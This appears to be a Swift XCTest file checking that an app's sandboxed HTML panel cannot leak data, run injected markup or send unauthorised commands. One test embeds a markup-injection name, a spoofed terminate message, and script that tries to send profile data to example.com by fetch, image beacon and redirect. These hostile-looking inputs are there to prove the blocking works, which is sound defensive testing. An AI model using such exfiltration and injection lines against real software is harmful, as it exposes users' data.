import SwiftUI
import SwiftTerm
import WebKit
import XCTest
import AFKCore
import AFKHost

@MainActor final class CustomizationViewTests: XCTestCase {
    private func host() -> HostController {
        let suite = "afk-panel-" + UUID().uuidString
        addTeardownBlock { UserDefaults.standard.removePersistentDomain(forName: suite) }
        return HostController(preferences: UserDefaults(suiteName: suite)!)
    }

    func testAPanelSeesNamesActsOnlyThroughAFKAndCannotReachOutside() async throws {
        _ = NSApplication.shared
        let host = host(); defer { host.shutdown() }
        let group = try XCTUnwrap(host.createGroup(name: "</script><b>API"))
        let session = try XCTUnwrap(host.create(groupID: group.id)); session.rename("Build")
        let html = """
            <p id=o></p><script>
            const log = text => o.innerText += text + "\\n", show = () => log(afk.state.sessions.map(s => s.name).join());
            show(); addEventListener("afk", show); log(afk.state.groups[0].name);
            afk.open(afk.state.sessions[0].id); webkit.messageHandlers.afk.postMessage({type: "terminate", id: "x"});
            fetch("https://example.com").then(() => log("LEAK"), () => log("fetch blocked"));
            const i = new Image(); i.onload = () => log("LEAK"); i.onerror = () => log("image blocked"); i.src = "https://example.com/x.png";
            setTimeout(() => { location = "https://example.com/?" + afk.state.profile }, 100);
            </script>
            """
        let coordinator = PanelView.Coordinator(); var asked: [String] = []
        coordinator.perform = { asked.append($0 + " " + $1) }
        let configuration = WKWebViewConfiguration(); configuration.userContentController.add(coordinator, name: "afk")
        let view = WKWebView(frame: CGRect(x: 0, y: 0, width: 300, height: 300), configuration: configuration)
        view.navigationDelegate = coordinator
        func state() -> PanelState { PanelState(host: host, look: Look(), profile: .personal, selected: session.id) }
        coordinator.load(view, html: html, state: state())
        func text() async -> String { (try? await view.evaluateJavaScript("document.body.innerText")) as? String ?? "" }
        func wait(for words: [String]) async {
            for _ in 0..<150 { let shown = await text(); if words.allSatisfy(shown.contains) { return }; try? await Task.sleep(for: .milliseconds(100)) }
        }
        await wait(for: ["fetch blocked", "image blocked"])
        session.rename("Deploy"); coordinator.update(view, state: state())
        await wait(for: ["Deploy"])
        let shown = await text()
        XCTAssertTrue(shown.contains("Build")); XCTAssertTrue(shown.contains("Deploy"), shown)
        XCTAssertTrue(shown.contains("</script><b>API"), "Names are data, never markup")
        XCTAssertTrue(shown.contains("fetch blocked")); XCTAssertTrue(shown.contains("image blocked")); XCTAssertFalse(shown.contains("LEAK"))
        XCTAssertEqual(asked, ["open " + session.id], "Anything outside the four commands is ignored")
        XCTAssertEqual(view.url?.scheme ?? "about", "about", "It cannot navigate away")
    }

    func testAPanelNeverSeesFoldersOrCommands() throws {
        let host = host(); defer { host.shutdown() }
        var bot = Bot(name: "Costs", instructions: "secret-instructions"); bot.directory = "/secret-folder"; bot.precheck = "secret-check"
        XCTAssertTrue(host.saveBot(bot))
        var look = Look(); look.actions = [.init(id: "a", title: "Deploy", command: "secret-command", directory: "/secret-folder")]
        let json = PanelState(host: host, look: look, profile: .personal, selected: nil).json
        XCTAssertTrue(json.contains("Costs")); XCTAssertTrue(json.contains("Deploy")); XCTAssertFalse(json.contains("secret"), json)
    }

    func testTheLookChangesATerminalInPlaceAndBack() throws {
        _ = NSApplication.shared
        let container = TerminalContainer(frame: CGRect(x: 0, y: 0, width: 800, height: 500))
        let original = (container.terminal.nativeBackgroundColor, container.terminal.font, container.terminal.caretColor)
        container.terminal.feed(text: "keep me")
        let size = (container.terminal.getTerminal().cols, container.terminal.getTerminal().rows)
        var look = Look.Terminal(); look.background = "#112233"; look.cursor = "#445566"; look.fontSize = 20
        look.ansi = Array(repeating: "#778899", count: 16)
        var proposed: TerminalSize?
        container.layoutSubtreeIfNeeded()
        container.viewportChanged = { proposed = $0 }
        container.look = look
        XCTAssertEqual(container.terminal.nativeBackgroundColor, NSColor(Color(hex: "#112233")!))
        XCTAssertEqual(container.terminal.font.pointSize, 20)
        XCTAssertEqual(container.terminal.getTerminal().cols, size.0); XCTAssertEqual(container.terminal.getTerminal().rows, size.1)
        XCTAssertEqual(container.terminal.getTerminal().getLine(row: 0)?.translateToString(trimRight: true), "keep me")
        container.layoutSubtreeIfNeeded()
        XCTAssertNotNil(proposed, "A new size asks for a new grid at once")
        container.look = Look.Terminal()
        XCTAssertEqual(container.terminal.nativeBackgroundColor, original.0)
        XCTAssertEqual(container.terminal.font, original.1); XCTAssertEqual(container.terminal.caretColor, original.2)
    }

    func testColorsAndElapsedTime() {
        XCTAssertNil(Color(hex: "red")); XCTAssertNotNil(Color(hex: "#a1B2c3"))
        XCTAssertNil(ActivityStatus.elapsed(59)); XCTAssertNotNil(ActivityStatus.elapsed(60))
        var look = Look(); XCTAssertTrue(look.terminalIsDark)
        look.terminal.background = "#FFFFFF"; XCTAssertFalse(look.terminalIsDark)
    }
}
